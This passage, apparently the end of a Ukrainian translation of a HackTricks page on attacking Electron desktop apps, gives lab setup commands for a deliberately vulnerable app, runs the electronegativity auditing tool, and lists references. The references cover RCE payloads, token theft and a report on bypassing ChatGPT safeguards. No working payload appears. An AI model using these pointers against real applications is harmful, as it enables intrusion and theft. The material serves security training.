# Vulnerable to IPC-based RCE
https://training.7asecurity.com/ma/webinar/desktop-xss-rce/apps/vulnerable3.zip

# Get inside the electron app and check for vulnerabilities
npm audit

# How to use electronegativity
npm install @doyensec/electronegativity -g
electronegativity -i vulnerable1

# Run an application from source code
npm install -g electron
cd vulnerable1
npm install
npm start
```

Колишня опублікована адреса для наявних закладок: [Десктопні застосунки Electron](https://book.hacktricks.wiki/en/network-services-pentesting/pentesting-web/electron-desktop-apps/index.html#rce-xss--contextisolation). Маршрут усієї сторінки перенаправляє сюди; історичний фрагмент не підтримується.

## <span class="translation-source-anchor" id="references"></span>Джерела

- [1] [Фішинг і збирання облікових даних у застосунках Electron](https://shabarkin.medium.com/unsafe-content-loading-electron-js-76296b6ac028)
- [2] [Довільне читання файлів у десктопному застосунку Facebook Messenger](https://medium.com/@renwa/facebook-messenger-desktop-app-arbitrary-file-read-db2374550f6d)
- [3] [Electron: використання відсутності ізоляції контексту — CureCon (англійською)](https://speakerdeck.com/masatokinugawa/electron-abusing-the-lack-of-context-isolation-curecon-en?slide=8)
- [4] [Практикум зі злому сучасних десктопних застосунків за допомогою XSS і RCE](https://www.youtube.com/watch?v=xILfQGkLXQo&t=22s)
- [5] [awesome-electronjs-hacking — добірка ресурсів про (не)безпеку Electron.js](https://github.com/doyensec/awesome-electronjs-hacking)
- [6] [Неправильне використання API Electron: перший вибір зловмисника](https://blog.doyensec.com/2021/02/16/electron-apis-misuse.html)
- [7] [Пейлоади RCE для nodeIntegration в Electron](https://7as.es/electron/nodeIntegration_rce.txt)
- [8] [RCE в один клік у застосунках Electron](https://shabarkin.medium.com/1-click-rce-in-electron-applications-79b52e1fe8b8)
- [9] [Небезпеки shell.openExternal() в Electron — численні шляхи до віддаленого виконання коду](https://benjamin-altpeter.de/shell-openexternal-dangers/)
- [10] [Дозвольте довільні URL — очікуйте довільного виконання коду](https://positive.security/blog/url-open-rce#windows-10-19042)
- [11] [Досягнення RCE у відомому японському чат-застосунку за допомогою застарілої функції Electron](https://flatt.tech/research/posts/escaping-electron-isolation-with-obsolete-feature/)
- [12] [Десктопний застосунок Discord — віддалене виконання коду](https://blog.electrovolt.io/posts/discord-rce/)
- [13] [Visual Studio Code — віддалене виконання коду в обмеженому режимі (CVE-2021-43908)](https://blog.electrovolt.io/posts/vscode-rce/)
- [14] [Крадіжка токена GitHub в один клік через ін’єкцію подій клавіатури у Webview VS Code](https://blog.ammaraskar.com/github-token-stealing)
- [15] [Проблема VS Code #319593: Webview можуть запускати довільні клавіатурні скорочення в основному робочому середовищі](https://github.com/microsoft/vscode/issues/319593)
- [16] [PR VS Code #319705: підтверджувати відкриття ноутбуків і припинити приймати контекст installExtension, наданий викликачем](https://github.com/microsoft/vscode/pull/319705)
- [17] [PR VS Code #319813: блокувати програмне повторне надсилання подій натискання клавіш і кліків із Webview ноутбуків](https://github.com/microsoft/vscode/pull/319813)
- [18] [VS Code 1.89 / локальні розширення робочого простору](https://code.visualstudio.com/updates/v1_89#_local-workspace-extensions)
- [19] [APPSEC Cali 2018 — MarkDoom: як я зламав усі основні IDE за 2 тижні](https://www.youtube.com/watch?v=a-YnG3Mx-Tg)
- [20] [ElectroVolt: злам популярних десктопних застосунків і виявлення нової поверхні атаки в Electron](https://www.youtube.com/watch?v=Tzo8ucHA5xw&list=PLH15HpR5qRsVKcKwvIl-AzGfRqKyx--zq&index=81)
- [21] [Безпека Electron](https://www.electronjs.org/docs/latest/tutorial/security)
- [22] [Параметри webPreferences для BrowserWindow в Electron](https://www.electronjs.org/docs/latest/api/browser-window#new-browserwindowoptions)
- [23] [REA: зворотна інженерія чого завгодно](https://github.com/morluto/rea)
- [24] [Відновлення артефактів JavaScript за допомогою REA](https://github.com/morluto/rea/blob/main/docs/javascript-artifact-reconstruction.md)
- [25] [Міжрівневі робочі процеси для застосунків JavaScript у REA](https://github.com/morluto/rea/blob/main/docs/javascript-application-workflows.md)
- [26] [Check Point Research — обхід режиму блокування ChatGPT](https://research.checkpoint.com/2026/chatgpt-lockdown-mode-bypass-phishing-malware-delivery-and-silent-data-exfiltration/)
